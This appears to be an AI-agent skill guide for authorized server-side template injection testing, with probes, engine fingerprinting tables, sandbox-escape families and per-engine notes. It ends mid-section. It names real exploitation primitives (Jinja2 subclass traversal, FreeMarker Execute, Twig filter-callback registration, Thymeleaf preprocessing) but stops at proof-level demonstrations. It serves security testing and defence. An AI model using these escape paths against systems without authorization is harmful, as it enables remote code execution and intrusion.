---
name: offensive-ssti
description: Identify and exploit server-side template injection in authorized tests: fingerprint the template engine, escape its sandbox, and build proof-of-concept RCE chains without destructive payloads.
---

# Server-Side Template Injection

Find where user input is compiled as a template instead of treated as data, fingerprint the engine behind it, and prove code execution with the smallest safe demonstration.

## Overview

**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

Prerequisites: working HTTP request/response fluency (raw requests, encoding, cookies), basic reading ability in at least one host language among Python, PHP, Java, Ruby, and JavaScript, and a local lab where candidate engines can be installed and probed offline. No prior RCE experience is assumed, but the tester must be able to read an engine's own documentation and error output literally.

Core concepts that everything else in this skill depends on:

- Template source vs. template data (CWE-1336, CWE-94 family): the vulnerability exists only when untrusted bytes become part of the program the engine parses. The OWASP SSTI Prevention Cheat Sheet names three crossings: input concatenated into template source (for example via Jinja2 `from_string()` or Flask `render_template_string()`), a fixed template passing a value to a feature that parses strings as code (FreeMarker `?eval` / `?interpret`, Twig `template_from_string()`), and input choosing the template name, path, or include target.
- Compilation model: most engines compile a template once into host-language code or bytecode, then execute it per render with a context. Injection therefore inherits the privileges and object graph of the rendering process, not of the template file.
- Context is capability: everything placed in the render context — request objects, configuration, ORM entities, helper functions — is reachable surface. OWASP's guidance to keep the render context minimal is a capability-reduction rule, not a style rule.
- Autoescaping is not a defence against SSTI: escaping applies to values a template prints, after the engine has already parsed template code (OWASP SSTI Prevention Cheat Sheet). Confusing the two layers is the most common defender error in this class.
- Sandbox is a layer, not a boundary: in-process sandboxes in Jinja2, Twig, and JavaScript `vm`-style runtimes have all been escaped in published fixes (Jinja2 sandbox hardening in 3.1.5 and 3.1.6; repeated Twig sandbox bypass fixes). Treat a working sandbox as risk reduction that must be combined with context minimisation and, for user-authored templates, process/container isolation.

Server-Side Template Injection (SSTI) occurs when an application embeds user input directly into a template that is then rendered by a template engine, instead of passing the input as data to a precompiled template. The distinction is fundamental:

- Safe pattern: `render("Hello {{ name }}", name=user_input)` — the input is a value; the engine escapes and prints it.
- Vulnerable pattern: `render("Hello " + user_input)` — the input becomes template source; anything the template language can express, the attacker can express.

Template languages are far more powerful than they look. Most provide expression evaluation, attribute access, filters, and some path to the host language's object model. From a single injection point, a tester can typically progress through arithmetic evaluation, object-graph traversal, sandbox escape, and finally operating-system command execution. SSTI therefore rates alongside SQL injection and deserialization in severity: confirmed SSTI with an RCE chain is usually a critical finding.

SSTI hides in places that do not look like "templates" at all: email and notification bodies the user can edit, PDF and report generators, CMS page builders, invoice and label formats, error pages that reflect input, name fields rendered into greetings, and any feature offering "personalisation" with placeholder syntax. The engine is frequently invisible from the outside, which is why this skill treats fingerprinting as a first-class phase: the correct payload for Jinja2 is inert text in Twig, and blind guessing wastes the engagement and pollutes logs.

> **The principle:** All exploitation in this skill stops at proof-of-concept: evaluate an arithmetic marker, read a harmless identifier (an environment name, a version string, a non-sensitive config key), or run a benign command such as `id` or `whoami` where the scope permits. No destructive payloads, no persistence, no data extraction beyond the agreed proof.

## When to use

Use this skill when:

- Input is reflected inside a rendered page, email, PDF, or message and the reflection point might be a template rather than static text.
- A feature lets users write or customise templates directly: email campaigns, invoice formats, report builders, CMS themes, notification templates, or signature generators.
- Error messages from the target mention a template engine, a template file, or a rendering exception.
- A probe such as `{{7*7}}` returns `49` — or returns an error that itself reveals engine behaviour.
- Code review shows string concatenation or formatting feeding a template render call, or a `render_string` / `from_string` / `compile` API receiving request data.
- A WAF or filter blocks obvious template syntax and you are engaged to test whether the injection is still exploitable through encoding or alternative syntax.
- You are validating a claimed SSTI fix: input moved to a data parameter, a sandboxed engine enabled, or dangerous attributes blocked.
- A page is served as `.shtml` / `.stm`, or otherwise passes through a web-server include processor (Apache `mod_include`, nginx `ngx_http_ssi_module`, legacy IIS SSI), and user input can land in the parsed page — SSI directive injection is covered by this skill (see the SSI deep dive below).
- Responses pass through a caching surrogate or CDN that may process Edge Side Includes (Akamai, Varnish, Fastly, Squid), and user input is reflected or stored into those responses without `<` / `>` being escaped — ESI tag injection is covered by this skill (see the ESI deep dive below).

> [!WARNING]
> Do not use this skill to test template features on systems outside the written scope, or to run payloads that modify data, spawn shells, or persist access. Proof means proof; the chain stops at demonstration.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Complete this gate and record it before sending the first probe. Template probes are active tests and belong in engagement notes like any other.

| Field | What to record |
|---|---|
| Target | Exact applications, endpoints, and features in scope, including email/PDF generation paths |
| Scope | Which input fields may be probed, and which environments (production vs. staging) are approved for exploitation-level proof |
| Permission | Written authorization: client, engagement reference, dates, named approver |
| Proof ceiling | The maximum demonstration allowed: arithmetic only, config read of named non-sensitive keys, or a benign OS command (`id`, `whoami`, `hostname`) — agreed in advance |
| Prohibited actions | No reverse shells, no file writes, no data modification, no reading of secret stores or credential files, no lateral movement |
| Accounts | Test accounts to use; whose mailbox or tenant receives generated emails/PDFs during testing |
| Data handling | How captured output is stored, and confirmation that no real user data will be pulled through the injection |
| Stop conditions | Application instability, unexpected access to real secrets, or any effect beyond the proof ceiling |
| Reporting channel | Recipient, format, and escalation path for critical findings |

Rules that apply throughout:

- Authorized use only. SSTI exploitation on systems you are not contracted to test is computer misuse in most jurisdictions.
- Prefer the lowest proof that establishes the class: arithmetic evaluation proves injection; object traversal proves engine access; one benign command proves RCE. Do not climb higher than the agreed ceiling.
- If a payload unexpectedly returns real secrets (full config dumps, credential files), stop, record only that the exposure occurred and its category, and notify the client through the agreed channel. Do not copy the secrets into your notes.
- Generated content (emails, PDFs, pages) created during testing goes only to test accounts and test recipients.
- One variable at a time during fingerprinting: ambiguous results usually mean two things changed at once.

## Workflow

```mermaid
flowchart LR
    A["1 · Find candidate injection points"] --> B["2 · Detect injection with polyglot and arithmetic probes"] --> C["3 · Provoke and read errors"] --> D["4 · Fingerprint the engine"] --> E["5 · Explore the object graph safely"] --> F["6 · Build the proof-of-concept chain"] --> G["7 · Confirm, bound, and document"] --> H["8 · Retest after remediation"]
```

### Phase 1 — Find candidate injection points

1. Inventory every place user input is rendered back: profile names in greetings, search-result headings, error pages, email subject and body editors, invoice and label templates, report titles, PDF generators, CMS content, webhook payload templates, and chat or notification personalisation.
2. Note which inputs are rendered immediately, which are stored and rendered later (second-order SSTI), and which are rendered in a different medium (email, PDF) where you must check a mailbox or a downloaded file to see the result.
3. Record for each candidate: endpoint, parameter, rendering context (HTML page, plain-text email, PDF, JSON field), and how you observe the output.

### Phase 2 — Detect injection with polyglot and arithmetic probes

1. Send a neutral marker string first and confirm where and how the input is reflected (escaped, truncated, or verbatim).
2. Send a template polyglot that exercises several engines at once, for example a string combining `{{...}}`, `${...}`, `#{...}`, and `<%= ... %>` arithmetic forms, and observe which parts evaluate, which print literally, and which error.
3. Follow with single-engine arithmetic probes: `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`, `{{7*'7'}}`. A result of `49` (or `7777777` for the string-multiplication form) confirms expression evaluation.
4. Distinguish SSTI from client-side template rendering (frameworks that evaluate in the browser) by checking whether the evaluation appears in the server's raw response before any JavaScript runs.
5. If probes print literally, do not conclude safety yet: the input may be rendered in a context that needs a different delimiter, or evaluation may happen in a second rendering pass. Move to Phase 3's error-based checks before ruling the point out.

### Phase 3 — Provoke and read errors

1. Send malformed template syntax (unclosed delimiters, invalid expressions, unknown filters) and capture full error output. Engines often identify themselves in exceptions: class names, package paths, template line numbers, and "syntax error in template" phrasing are fingerprints.
2. Trigger type errors deliberately (for example, arithmetic on an undefined variable) and compare messages across candidate inputs.
3. Check whether error verbosity differs between environments and note any stack trace that names the engine, its version, or the host framework.
4. Record every distinct error verbatim in your notes; fingerprinting in Phase 4 depends on exact wording.

### Phase 4 — Fingerprint the engine

1. Apply the decision probes in the fingerprinting tables: delimiter style, string multiplication behaviour, comment syntax, and filter syntax each split the engine space.
2. Confirm with an engine-specific feature probe (a filter, function, or attribute that exists in only one candidate engine).
3. Identify the host language and framework as well as the engine; the RCE chain depends on the language's object model, not just the template syntax.
4. Note sandbox status: some engines (or configurations) restrict attribute access. Behaviour such as blocked dunder access or missing builtins tells you a sandbox is present and shapes Phase 6.

### Phase 5 — Explore the object graph safely

1. From the injection point, evaluate harmless introspection: the type of the rendering context, a non-sensitive configuration value, the engine version, or the application's name.
2. Map which attribute-access styles work: dot access, bracket access, `attr()`-style filters, and getter methods. Filters often block one spelling while allowing another.
3. Identify reachable dangerous primitives conceptually — classes, functions, or helpers that could lead to command execution — but execute only up to the agreed proof ceiling.
4. If output is not returned (blind SSTI), establish an oracle: conditional output differences, error/no-error, or response timing driven by a template-side sleep or heavy computation, kept small enough to avoid degrading the target.

### Phase 6 — Build the proof-of-concept chain

1. Assemble the shortest chain from injection to the agreed proof: typically expression -> object traversal -> dangerous class or function -> benign command or identifier read.
2. Where a sandbox blocks the direct route, apply the escape families in Techniques: alternative attribute spellings, filter-based access, string concatenation to rebuild blocked names, and engine-specific helper functions.
3. Test the chain in the least privileged context first if several exist; a chain that works in an admin-only template editor and one that works in a public name field are different severities.
4. Keep the final payload deterministic and side-effect free: fixed marker output, no writes, no network calls, no sleeps beyond a minimal oracle delay.

### Phase 7 — Confirm, bound, and document

1. Re-run the final proof payload three times to confirm reliability and capture raw request/response pairs.
2. Record the exact engine, version if known, sandbox status, and every step of the chain with the payload used at each step.
3. State the impact honestly: what was demonstrated, and what a full attacker chain could reach, clearly labelled as potential.
4. Note which inputs, endpoints, and rendering contexts share the vulnerable pattern so the client can fix the class, not just the instance.

### Worked walkthrough — from reflected name field to fingerprinted, bounded proof

This walkthrough is a composite of the documented PortSwigger Web Security Academy methodology (detect, identify, exploit, using the engine's own documentation) applied to a generic in-scope target. Payloads stop at the proof ceiling.

| Step | Action | Observation that decides the next step |
|---|---|---|
| 1 | Submit a unique plain marker (for example a distinctive nonsense word) in the display-name field and view the greeting page, the confirmation email, and the profile PDF | Marker appears in all three; the email and PDF are second-order rendering contexts and must each be tested, not assumed to share the web page's engine |
| 2 | Submit the polyglot probe combining `{{7*7}}`, `${7*7}`, `#{7*7}`, and `<%= 7*7 %>` forms | Web page prints the input literally; the confirmation email body shows `49` where the `{{7*7}}` segment stood. Conclusion: injection lives in the email rendering path, not the web path — a result that single-context testing would have missed |
| 3 | In the email context only, submit `{{7*'7'}}` | Result `7777777`: Python string-repetition semantics. Candidate set narrows to a Python engine (Jinja2 family); Twig would have returned `49` |
| 4 | Submit an unclosed delimiter and then an unknown-filter probe in the email context; capture the error text returned in the bounced/preview copy | Error wording names the Jinja2 filter namespace. Second independent discriminator obtained (error fingerprint plus multiplication semantics), satisfying the two-discriminator rule |
| 5 | Submit a harmless context probe that prints only the application name already visible in the email footer | Value returns. Context access is proven without touching configuration or secrets |
| 6 | Test attribute-access spellings one at a time (dot, bracket, `attr()` filter) against a harmless attribute | Dot-dunder spelling is refused with a sandbox-style error; bracket spelling is also refused. Record: a sandboxed configuration is present and holding at this step |
| 7 | Stop at the ceiling | Finding is written as: confirmed SSTI in the email rendering path, Jinja2-family, sandbox present and blocking the tested traversal spellings; demonstrated impact is expression evaluation plus harmless context read; RCE is recorded as potential, not demonstrated. No public RCE payload is fired "just to see" |
| 8 | Retest hook | After the fix (input passed as data), re-run steps 2–6 in all three contexts; the email context must print every probe literally |

Lessons the walkthrough is designed to teach: test every rendering context separately; require two discriminators before naming an engine; and let a holding sandbox cap the claimed severity honestly instead of escalating past the agreed ceiling to chase a headline.

### Phase 8 — Retest after remediation

1. Re-run the detection probes and the full proof chain against the fixed build.
2. Test the neighbouring bypasses (alternative delimiters, encodings, attribute spellings) to confirm the fix addresses the class.
3. Confirm legitimate template functionality still works for real users, so the fix did not simply break the feature.

## Techniques

### Detection probes

| Probe | What it tests | Positive signal | Notes |
|---|---|---|---|
| `{{7*7}}` | Jinja2, Twig, Nunjucks, Liquid-style engines | `49` in output | Literal output means this delimiter family is not evaluating here |
| `${7*7}` | Freemarker, Thymeleaf, EL, Velocity-adjacent syntax | `49` in output | Also used by client-side frameworks; verify server-side evaluation |
| `#{7*7}` | Ruby ERB-adjacent interpolation, Pug/Jade, some Java engines | `49` in output | In some engines `#{}` is string interpolation only, not full expressions |
| `<%= 7*7 %>` | ERB, EJS, JSP expression tags | `49` in output | Scriptlet-style tags indicate a powerful engine with direct language access |
| `{{7*'7'}}` | String repetition semantics | `7777777` (Python-backed) vs `49` (PHP-backed Twig) | Classic Jinja2-vs-Twig discriminator |
| `{7*7}` or `%{7*7}` | Smarty and miscellaneous engines | `49` in output | Smarty uses single braces; collisions with CSS/JSON in the page are common |
| `{{config}}` style context probe | Access to the rendering context object | Application configuration or object representation printed | Attempt only after injection is confirmed; treat returned data under the scope's data rules |
| Unclosed delimiter `{{` | Error-based fingerprinting | Engine-specific syntax error | Error text often names the engine outright |
| Unknown filter `{{x\|no_such_filter}}` | Filter namespace existence | "Unknown filter" error naming the engine's filter set | Error wording differs sharply between engines |
| Comment probe `{# comment #}` vs `{{/* */}}` styles | Comment syntax | Comment removed from output vs printed literally | A cheap discriminator early in fingerprinting |

### Engine fingerprinting matrix

| Engine | Language | Delimiters | String multiply `7*'7'` | Distinguishing features | Sandbox notes |
|---|---|---|---|---|---|
| Jinja2 | Python | `{{ }}`, `{% %}`, `{# #}` | `7777777` | Filters with `\|`, `attr()` filter, rich builtin set | SandboxedEnvironment blocks unsafe attributes; plain Environment does not |
| Twig | PHP | `{{ }}`, `{% %}`, `{# #}` | `49` | `_self` context, `{{ dump() }}` in debug, filters like `join`, `replace` | Sandbox extension exists but is opt-in and policy-driven |
| Nunjucks | JavaScript (Node) | `{{ }}`, `{% %}` | Errors or coerces per JS semantics | Jinja-like syntax on a JS object model; `range`, `cycler` globals | No real sandbox by default; JS object graph reachable |
| Liquid | Ruby / many ports | `{{ }}`, `{% %}` | Not applicable (no such operator) | Deliberately limited: no arbitrary attribute traversal | Designed to be safe for user templates; true SSTI impact is limited unless drops expose dangerous objects |
| Freemarker | Java | `${ }`, `<# >` | Type error | `?builtin` syntax (`?upper_case`, `?api`), `.data_model`, strong typing errors | `?api` and class exposure depend on configuration; SAFER_RESOLVER settings matter |
| Velocity | Java | `$var`, `#directive` | Type error | `#set`, `#foreach` directives, `$class` introspection paths | Class-field access restrictions are configuration-dependent |
| Thymeleaf | Java | `${ }`, `#{ }`, `th:` attributes | Type error | SpringEL expressions; `__${...}__` preprocessing syntax | Expression restrictions tightened across versions; version matters |
| ERB | Ruby | `<%= %>`, `<% %>` | String repetition works Ruby-style | Full Ruby in scriptlets; `<% %>` executes without output | No sandbox; injection is effectively direct code execution |
| EJS | JavaScript (Node) | `<%= %>`, `<% %>` | JS semantics | Full JavaScript in scriptlets | No sandbox; treat as direct code execution |
| Pebble | Java | `{{ }}`, `{% %}` | Type error | Jinja-like syntax, Java object model, strict variable mode option | Method access restricted by default more than Jinja2 |
| Smarty | PHP | `{ }`, `{* *}` comments | PHP semantics | `{php}` tags on old versions, modifiers with `\|` | Security mode exists; version and configuration decide exposure |
| Handlebars | JavaScript / many | `{{ }}` | Not applicable | Helpers, `{{#each}}`; prototype-access restrictions in modern versions | Designed for logic-less templates; escapes usually involve helper or prototype abuse rather than classic SSTI |
| Mako | Python | `${ }`, `<% %>` | Python semantics | Full Python in control lines | No sandbox; direct code access |
| Django Templates | Python | `{{ }}`, `{% %}` | Not applicable | Deliberately restricted: no arbitrary attribute calls, filters only | Classic RCE chains generally fail by design; impact usually limited to information disclosure via context objects |

### Reading the fingerprint results

| Observation | Likely conclusion | Next probe |
|---|---|---|
| `{{7*7}}` -> `49`, `{{7*'7'}}` -> `7777777` | Jinja2 or another Python engine | Engine-specific filter probe; check for sandbox behaviour |
| `{{7*7}}` -> `49`, `{{7*'7'}}` -> `49` | Twig | Twig-only function probe; check debug/dump availability |
| `${7*7}` -> `49`, errors mention `.ftl` or FreeMarker classes | Freemarker | Builtin syntax probe such as `?upper_case` on a string |
| `<%= 7*7 %>` evaluates | ERB, EJS, or JSP family | Language-specific literal or function to split Ruby vs JavaScript vs Java |
| All probes literal, errors reveal nothing | Input may be data-bound (safe), rendered client-side, or rendered in a second pass | Stored/second-order check: save the input and view every place it is later rendered |
| Probes evaluate but attribute access is blocked | Sandboxed engine configuration | Sandbox-escape families below; impact may cap at information disclosure |
| Evaluation only inside an admin template editor | Intentional template feature | Assess as a privilege issue: can lower-privileged users reach it, and is the sandbox adequate? |

### Jinja2 exploitation path (proof level)

| Step | Technique | Purpose | Proof-level stopping point |
|---|---|---|---|
| 1 | Arithmetic and string probes | Confirm evaluation and Python semantics | `49` / `7777777` observed |
| 2 | Context introspection | Print a harmless context value (application name, a non-secret config key) | One benign value returned |
| 3 | Attribute traversal | Walk from a string or object literal through class and subclass relationships toward a useful class | Reach a known class name and print its name only |
| 4 | Function access | Locate a function with an execution or file capability via the traversed classes | Identify the callable; do not yet invoke beyond step 5 |
| 5 | Benign execution | Invoke with a harmless argument: `id`, `whoami`, or reading a non-sensitive version file | Command output marker captured |
| 6 | Sandbox check | If SandboxedEnvironment is active, note which attributes are refused | Record the refusal messages as evidence the sandbox works or leaks |

Attribute-access variants to try when the direct spelling is filtered: dot access, bracket access with a string key, bracket access with a concatenated string, the `attr()` filter, `request`-object mediated access in Flask contexts, and getter-style method names. Change one spelling at a time and log which the filter stops.

### Twig exploitation path (proof level)

| Step | Technique | Purpose | Proof-level stopping point |
|---|---|---|---|
| 1 | Arithmetic probes with Twig semantics | Confirm engine family | `{{7*'7'}}` returns `49` |
| 2 | Context enumeration | Use `_self` and environment references to identify the Twig environment object | Environment class name printed |
| 3 | Filter/function abuse | Abuse a filter that accepts callbacks or a function that loads templates from strings | Load a marker template that prints a fixed string |
| 4 | Registration primitives | Where reachable, engine methods that register custom filters or functions backed by PHP callables | Register a harmless marker only |
| 5 | Benign execution | If a PHP callable chain is established, invoke a benign function such as one returning the PHP version | Version string captured |
| 6 | Sandbox policy review | If the sandbox extension is enabled, test whether its whitelist permits the chain anyway | Record which policy entries allowed or blocked each step |

### Java engine paths (Freemarker, Velocity, Thymeleaf)

| Engine | Known primitive families | Proof-level demonstration | Key configuration questions |
|---|---|---|---|
| Freemarker | `?api` on objects, utility classes reachable from the data model, template-loading APIs that accept strings | Print a class name or evaluate a benign utility function | Is `api` builtin enabled? Which class resolver is configured? Are utility objects in the model? |
| Velocity | Class introspection through `$class`-style references, field access on reachable objects | Print a reachable object's class name | Are ClassField-style restrictions enabled? Is a secure uberspector in use? |
| Thymeleaf | SpringEL evaluation, preprocessing expressions `__${...}__`, fragment and utility objects | Evaluate a benign SpringEL expression returning a constant or version value | Which Thymeleaf/Spring versions? Are expression restrictions from later versions in force? |
| Pebble | Method invocation on model objects, engine extension points | Invoke a harmless getter on a model object | Is strict-variables mode on? Which methods does the default policy allow? |

### JavaScript engine paths (Nunjucks, EJS, Handlebars)

| Engine | Primitive families | Proof-level demonstration | Notes |
|---|---|---|---|
| Nunjucks | JS object traversal: `constructor` chains from literals toward function constructors | Reach and print a constructor's name; evaluate a constant expression through it | Mirrors prototype-based chains; keep the final step at a constant or `process.version`-style identifier only if scope permits |
| EJS | Direct JavaScript in scriptlets | A benign expression printing a fixed marker or the runtime version | No sandbox exists; the finding is RCE by design once injection is proven |
| Handlebars | Helper abuse, prototype-access edge cases in older versions | Evaluate a helper-based marker | Modern versions block prototype access by default; version identification is essential |

### Sandbox escape families

| Family | Idea | Works against | Signal |
|---|---|---|---|
| Alternative attribute spelling | Same attribute reached via brackets, `attr()` filters, or getters instead of dots | Filters that pattern-match dot-dunder strings | Attribute resolves under one spelling only |
| String reconstruction | Build blocked names by concatenation, character codes, or format operations | Keyword blocklists for names like `__class__` or `subclasses` | Reconstructed name evaluates where the literal was refused |
| Filter-mediated access | Use engine filters that internally perform attribute or item access | Sandboxes that block syntax but not filter internals | A filter returns the attribute the syntax could not |
| Context-object leverage | Reach powerful objects already in the rendering context (request objects, application objects, environment objects) | Sandboxes that restrict literals but expose a rich context | A context object's class name prints successfully |
| Error-page second pass | Inject into a value that an error handler renders again with a different, weaker engine configuration | Split configurations between main and error rendering | Payload inert on the main page evaluates on the error page |
| Encoding and case tricks | Mixed encodings, whitespace variants, comment insertion inside expressions | WAF and naive input filters in front of the engine | Probe passes the filter and still parses in the engine |
| Polyglot payload shapes | Payloads valid in two engines, used where the rendering engine differs by code path | Multi-engine applications (web view vs. email view) | Same stored input evaluates differently across channels |

### Blind SSTI oracles

| Oracle | Construction | Reading |
|---|---|---|
| Boolean output | Conditional expression prints marker A when true, marker B when false | Compare rendered output per condition |
| Error oracle | Expression engineered to error only when a condition holds | Error presence answers one yes/no question per request |
| Timing oracle | Conditional heavy computation or short sleep (kept minimal) | Response-time difference answers the condition; calibrate against baseline jitter |
| Out-of-band oracle | Only where the engine can trigger a network call and scope permits it | A callback confirms evaluation; use marker tokens only, never extracted data |
| Length oracle | Conditional changes output length by a known amount | Byte-count comparison answers the condition |

Blind work is slow and noisy: agree the question budget with the proof ceiling, extract identifiers (engine name, version) rather than bulk data, and stop once the class is proven.

### Fingerprinting methodology — ordered decision procedure

Fingerprinting is a decision procedure, not a payload lottery. Run the stages in order; each stage's result constrains the next probe set. This ordering follows the detect → identify → exploit methodology formalised in James Kettle's PortSwigger research and the Web Security Academy labs.

| Stage | Probe family | What it splits | Failure mode to avoid |
|---|---|---|---|
| 1. Evaluation? | One arithmetic probe per delimiter family | Evaluating vs. literal reflection | Declaring "no SSTI" after only `{{ }}` when the engine uses `${ }` or `<%= %>` |
| 2. Delimiter family | `{{ }}`, `${ }`, `#{ }`, `<%= %>`, `{ }`, `*{ }` (Thymeleaf selection expressions) | Broad engine families | Treating `${ }` evaluation as proof of FreeMarker — Thymeleaf, EL, Mako, and Groovy-style engines share it |
| 3. Semantics discriminator | `{{7*'7'}}`, division and string-concat behaviour, boolean rendering (`true` vs `True` vs `1`) | Jinja2 vs. Twig; Python vs. PHP vs. Java coercion rules | Relying on a single discriminator; coercion differs across versions of the same engine |
| 4. Syntax discriminator | Comment forms (`{# #}`, `{* *}`, `<%-- --%>`, `##` in Velocity), filter separator (`\|` vs. method calls vs. `?builtin`) | Engines inside one delimiter family | Sending filters before confirming plain expressions evaluate — a filter error can mask a working injection |
| 5. Error fingerprint | Unclosed delimiter, undefined variable, unknown filter, wrong-type arithmetic | Exact engine, often exact major version | Discarding error bodies; record them verbatim, they are the highest-density fingerprint available |
| 6. Feature confirmation | One feature unique to the leading candidate: FreeMarker `?upper_case`, Twig `{{ dump() }}` under debug, Jinja2 `attr()` filter, Velocity `#set` directive, Thymeleaf `__${...}__` preprocessing | Confirms or refutes the leading candidate | Skipping confirmation and building a full chain for the wrong engine |
| 7. Sandbox probe | Harmless dunder/prototype/class attribute read under multiple spellings | Sandboxed vs. unsandboxed configuration | Interpreting one blocked spelling as "sandboxed, safe" — test the spelling matrix first |

Polyglot probes — use and limits:

| Polyglot shape | Purpose | Limit |
|---|---|---|
| Combined-delimiter string containing `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>` segments | One-request sweep across delimiter families | Segments can interfere: an early unclosed delimiter in one engine's grammar can error the whole render and hide a later segment's evaluation. Follow up per-family regardless |
| Error-forcing polyglot (deliberately malformed across families, of the kind popularised by PortSwigger's research) | Provoke an engine-identifying exception in a single request | Error output may be suppressed in production; a silent response is inconclusive, not negative |
| Stored polyglot (same string saved once, observed in web, email, PDF, and admin contexts) | Detect that different contexts run different engines | Requires a distinct observation channel per context; budget time for email/PDF delivery latency |

### Per-engine deep notes — escape classes, conditions, and traps

#### Jinja2 (Python)

| Aspect | Documented behaviour |
|---|---|
| Reachable graph | From any object: `__class__` → `__mro__` → `__subclasses__()` enumerates every loaded subclass of `object`; globals of reachable functions via `__globals__`; Flask adds `request`, `config`, `session`, `url_for`, `get_flashed_messages` globals and helpers such as `cycler`, `joiner`, `namespace`, and `lipsum` whose `__globals__` historically expose `os` |
| Index fragility | Subclass indexes are not stable across Python versions, installed packages, or even import order. Any chain that hard-codes an index is deployment-specific; enumerate and search the list at proof time, and record the index plus the environment it was proven in |
| SandboxedEnvironment | Blocks attributes the environment judges unsafe (dunders and internal attributes) via `is_safe_attribute()` / `is_safe_callable()`; `ImmutableSandboxedEnvironment` additionally blocks item mutation. Escapes in the wild have repeatedly used ordinary language features and overlooked attributes rather than parser bugs — hence the "layer, not boundary" rule |
| Filter-mediated routes | The `attr()` filter performs attribute access through filter code, which is why it is tested separately from dot syntax when filters pattern-match source text |
| Trap | `{{ config }}` works in Flask contexts, not in bare Jinja2. A failed `config` probe does not refute Jinja2 |

#### Twig (PHP)

| Aspect | Documented behaviour |
|---|---|
| Semantics tell | `{{7*'7'}}` evaluates numerically to `49` (PHP coercion), the classic split from Jinja2 |
| Reachable graph | `_self` references the current template; in older Twig lines `_self.env` exposed the Environment object, from which filter/function registration primitives (`registerUndefinedFilterCallback`, `getFilter`) were abused. Modern Twig versions removed or restricted parts of this surface — version identification decides whether the historical chain is even applicable. State the version evidence before claiming the chain |
| Callback filters | Filters/functions that accept PHP callables (for example sort/filter-style callbacks in some configurations) are the recurring Twig primitive class: the engine feature is legitimate, the callable choice is the exploit |
| Sandbox | The sandbox is an extension with an explicit `SecurityPolicy` allowlist (tags, filters, functions, methods, properties). It is opt-in; an installed-but-not-enabled sandbox is no control. Recent Twig releases shipped multiple sandbox-bypass fixes, confirming the layer-not-boundary model |
| Trap | Symfony applications may render the same user value through Twig on the web path and a different stack in mailers; fingerprint each path |

#### FreeMarker (Java)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | `${ }` interpolation, `<#directive>` forms, and `?builtin` suffixes (`?upper_case`, `?has_content`, `?api`, `?new`) |
| Dangerous builtins | `?new` instantiates classes implementing `TemplateModel`; the documented utility class `freemarker.template.utility.Execute` is the canonical proof primitive in the engine's own Javadoc tradition (the PortSwigger "SSTI using documentation" lab is built on exactly this). `?eval` and `?interpret` evaluate strings as expressions/templates — OWASP lists them as code-parsing features that must never receive untrusted values |
| Configuration decides exposure | `api_builtin_enabled` (default disabled in modern configuration), the `new_builtin_class_resolver` setting (`ALLOWS_NOTHING_RESOLVER` vs. `SAFER_RESOLVER` vs. unrestricted), the object wrapper's member-access policy, and whether utility objects sit in the data model. Record all four before rating severity |
| Trap | Strongly typed errors ("cannot multiply string by number"-style messages) are FreeMarker fingerprints, not failures — capture them |

#### Velocity (Java)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | `$reference` variables and `#directive` forms (`#set`, `#foreach`, `#if`); formal notation `${...}` also exists, which is why `${7*7}` alone cannot separate Velocity from FreeMarker |
| Reachable graph | References expose Java objects; class access via `.class`-style properties on reachable references and reflective chains toward `Class.forName` / runtime classes are the documented escape class. The "secure uberspector" and class-field restrictions are configuration, not defaults to assume |
| Real-world anchor | CVE-2019-11581 (Jira Server/Data Center): Velocity template injection in the ContactAdministrators and SendBulkMail actions allowed unauthenticated RCE when an SMTP server was configured and the Contact Administrators form was enabled (Atlassian advisory, 2019-07-10). The lesson generalises: email-template rendering paths are first-class SSTI surface |
| Trap | Velocity's quiet reference notation (`$!var`) suppresses errors for missing references, which can make blind contexts look inert |

#### Thymeleaf (Java / Spring)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | `th:` attributes, `${ }` variable expressions, `*{ }` selection expressions, `#{ }` message expressions, and `__${...}__` expression preprocessing |
| Preprocessing is the trap | `__${...}__` fragments are evaluated before the surrounding expression — including when user input lands in a view name or fragment selector. The canonical vulnerable pattern is a controller returning a view name built by concatenating request input (for example `"welcome :: " + name`), letting preprocessing evaluate SpringEL (`T(...)` type expressions reach arbitrary Java types) before any template file is read |
| EL, not just templates | Once preprocessing evaluates, the payload language is SpringEL, not Thymeleaf syntax. Classify and report it as template-triggered expression-language injection (CWE-917 alongside CWE-1336) so the fix lands at both layers |
| Version sensitivity | Thymeleaf 3.1 added and then repeatedly hardened restricted-expression behaviour; which objects and syntax patterns are reachable differs materially by exact version. Never transplant a chain across versions without local reproduction |
| Trap | A payload can be inert in `th:text` (escaped, data-bound) and live in the view-name path of the same application. Test controller return values, redirect strings, and fragment names as injection contexts, not only page fields |

#### ERB (Ruby) and EJS (Node)

| Engine | Documented behaviour |
|---|---|
| ERB | `<% %>` executes Ruby without output, `<%= %>` executes and prints. There is no sandbox in standard ERB: confirmed injection is direct Ruby execution, and the proof ceiling (a benign `id`-class call where scope permits) is the only restraint. ERB also supports a trim-mode and alternative tag settings in some deployments — error text reveals them |
| EJS | Same tag family on JavaScript. `<%- %>` prints unescaped. EJS compiles templates to JavaScript functions; injection is direct JS execution. Distinguish ERB from EJS by language literals and error wording (Ruby vs. V8/Node phrasing), not by tags alone |
| Shared trap | Because both are "already code", teams sometimes dismiss findings as "the feature working as intended". The finding is that untrusted input reached the code position; intended template authors and untrusted input are different trust classes |

#### Handlebars (JavaScript and ports)

| Aspect | Documented behaviour |
|---|---|
| Design position | Logic-less by design: no arbitrary expression language. Classic SSTI chains generally do not apply; the risk classes are helper abuse and prototype access |
| Prototype access | Handlebars 4.6.0 introduced restrictions on prototype property/method access (`__proto__`, `constructor` paths), controlled by `allowProtoPropertiesByDefault` / `allowProtoMethodsByDefault`. CVE-2021-23369 (fixed in 4.7.7) allowed RCE when untrusted templates were compiled with certain options, via the property-lookup path. CVE-2019-19919 is the earlier prototype-access RCE in the same family |
| Conditions | Exploitation needs untrusted template compilation or a dangerous registered helper / compat-mode option — not mere data rendering. Verify the compile path before claiming severity |
| Trap | "Logic-less, therefore safe" fails when applications register powerful custom helpers; audit the helper registry as part of the context review |

#### Nunjucks (Node)

| Aspect | Documented behaviour |
|---|---|
